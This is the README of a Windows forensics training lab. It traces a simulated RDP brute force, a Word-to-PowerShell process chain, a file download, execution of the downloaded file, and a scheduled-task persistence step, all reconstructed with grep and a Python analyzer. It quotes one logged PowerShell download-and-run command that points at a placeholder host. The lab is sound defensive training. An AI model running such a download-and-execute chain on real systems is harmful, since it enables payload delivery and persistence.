# Windows Forensics Security Lab

## Project Overview

This project documents a SOC-style Windows forensic investigation of a controlled, educational event dataset. The investigation was completed manually first with Linux/Kali command-line tools. A Python analyzer was then used to automate the same event triage, correlation, and timeline reconstruction.

This is not a production incident, and the evidence does not establish that a real attacker or real compromise existed.

## Objectives

- Triage Windows authentication, process-creation, PowerShell, and scheduled-task events.
- Correlate repeated failed Remote Desktop logons with a later successful logon.
- Reconstruct relevant parent-child process relationships.
- Trace a PowerShell download, subsequent file execution, and scheduled-task configuration.
- Compare manual investigative results with repeatable Python output.
- Produce a concise, evidence-based analyst report.

## Lab Environment

- Controlled Windows event dataset containing 17 text-formatted events
- Kali Linux command line for the primary manual investigation
- Python 3 for the later automation layer
- Windows Event IDs represented as structured key-value records

## Windows Event IDs Investigated

| Event ID | Meaning | Count |
| --- | --- | ---: |
| 4624 | Successful logon | 4 |
| 4625 | Failed logon | 5 |
| 4688 | New process created | 6 |
| 4698 | Scheduled task created | 1 |
| 4104 | PowerShell script block executed/logged | 1 |

## Logon Types

| Logon type | Meaning |
| --- | --- |
| 2 | Local interactive logon |
| 3 | Network logon |
| 10 | RemoteInteractive; commonly associated with RDP |

## Investigation Workflow

Windows Event Evidence → Initial Event-ID Triage → Authentication Investigation → RDP Brute-Force Correlation → Process-Tree Analysis → PowerShell Investigation → File Execution Analysis → Persistence Investigation → Forensic Timeline Reconstruction → Python Automation → Analyst Report

## Manual Forensic Analysis

The event evidence was examined manually before the analyzer was created. Focused `grep`, `sort`, and `uniq` commands established the event distribution, isolated failed and successful logons, reviewed administrator activity, and examined process, PowerShell, and scheduled-task records. The exact investigation commands and their evidentiary purpose are recorded in [analysis/manual-windows-forensics.md](analysis/manual-windows-forensics.md).

![Manual Event-ID triage](screenshots/manual-event-id-triage.png)

## Key Findings

### Possible RDP Brute Force

Five Event ID 4625 records show failed Logon Type 10 attempts against `administrator` from `203.0.113.50` between 19:10:02 and 19:10:24. An Event ID 4624 successful Logon Type 10 record for the same account and source follows at 19:10:31. In this controlled dataset, the sequence is consistent with possible RDP brute-force activity followed by a successful RDP logon. The source address is a lab value, not evidence of a real attacker.

![Manual RDP and administrator timeline](screenshots/manual-rdp-bruteforce-investigation.png)

### Suspicious Process Chain

The administrator activity contains this parent-child sequence:

```text
explorer.exe
└── WINWORD.EXE
    └── powershell.exe
        └── C:\Users\Public\file.exe
```

Microsoft Word launching PowerShell is suspicious in the context of the surrounding lab evidence; it is not inherently malicious in every environment.

### PowerShell Download Activity

At 19:11:20, Event ID 4104 records `Invoke-WebRequest http://example.test/file.exe -OutFile C:\Users\Public\file.exe`. The evidence indicates that PowerShell retrieved the controlled lab URL and wrote the result to the stated path. It does not establish that `example.test` or the file was malicious.

### File Execution

At 19:11:29, Event ID 4688 records `powershell.exe` launching `C:\Users\Public\file.exe` under the `administrator` account.

### Scheduled-Task Persistence

At 19:12:07, Event ID 4698 records creation of `WindowsUpdateCheck`, configured to execute the same file with an `AtLogon` trigger. In this timeline, that configuration is evidence of possible persistence. The dataset does not show execution after a reboot or later logon.

![Analyzer correlation, persistence, and timeline output](screenshots/forensic-analyzer-persistence-timeline.png)

## Forensic Timeline

| Time | Evidence |
| --- | --- |
| 19:10:02–19:10:24 | Five failed RDP logons |
| 19:10:31 | Successful RDP logon from the same source to the same account |
| 19:11:02 | `WINWORD.EXE` started |
| 19:11:18 | `WINWORD.EXE` launched `powershell.exe` |
| 19:11:20 | PowerShell used `Invoke-WebRequest` to download `file.exe` |
| 19:11:29 | PowerShell launched `C:\Users\Public\file.exe` |
| 19:12:07 | `WindowsUpdateCheck` scheduled task created with an `AtLogon` trigger |

High-level sequence: repeated failed RDP attempts → successful RDP logon → Word execution → PowerShell execution → file download → file execution → scheduled-task configuration.

## Python Forensic Analyzer

The analyzer reads the evidence log, counts Event IDs, prints successful and failed logons, correlates repeated failed RDP attempts with a later success, lists process creation, identifies the two relevant process relationships, displays Event ID 4104 and 4698 evidence, reconstructs administrator activity, and prints an analyst summary.

Run it from the repository root:

```bash
python3 scripts/forensic_analyzer.py
```

The script resolves the evidence path relative to its own location, so it can also be invoked from another working directory. The preserved output in `analysis/forensic_report.txt` was originally generated with `python3 forensic_analyzer.py > forensic_report.txt` before the files were reorganized.

## Evidence

- `evidence/windows_events.log`: controlled 17-event source dataset
- `analysis/forensic_report.txt`: preserved analyzer output evidence
- `screenshots/`: selected images from the manual and automated investigation

Normal comparison context remains distinct from the findings. It includes MHMD local Logon Type 2 activity, `explorer.exe` launching Chrome and Notepad, and a `backupsvc` network logon from `192.168.1.20` followed by `services.exe` launching `backup.exe`.

## Repository Structure

```text
windows-forensics-security-lab/
├── README.md
├── evidence/
│   └── windows_events.log
├── scripts/
│   └── forensic_analyzer.py
├── analysis/
│   ├── forensic_report.txt
│   └── manual-windows-forensics.md
├── incident-reports/
│   └── windows-forensics-investigation.md
└── screenshots/
    ├── forensic-analyzer-persistence-timeline.png
    ├── manual-event-id-triage.png
    └── manual-rdp-bruteforce-investigation.png
```

## Skills Demonstrated

- Windows Event ID triage and authentication analysis
- RDP logon correlation
- Parent-child process analysis
- PowerShell script-block review
- Scheduled-task persistence analysis
- Timeline reconstruction
- Python-based forensic automation
- SOC investigation reporting

## Limitations

- The source is a small, controlled text dataset rather than native EVTX files.
- The records do not include host, session, logon ID, command-line, hash, file-content, network, or endpoint-response telemetry beyond the listed fields.
- The successful RDP logon is a correlation finding; the dataset does not prove real credential compromise.
- The downloaded file is not analyzed and must not be characterized as malware.
- The scheduled task was configured with `AtLogon`, but persistence was not observed across a reboot or future logon.
- No containment or remediation actions were performed.

## Key Takeaways

The dataset supports a true-positive identification of simulated suspicious Windows activity within an authorized lab dataset. The strongest conclusion comes from correlating authentication, process, PowerShell, file-execution, and scheduled-task records in time—not from treating any single event as proof of a real compromise.
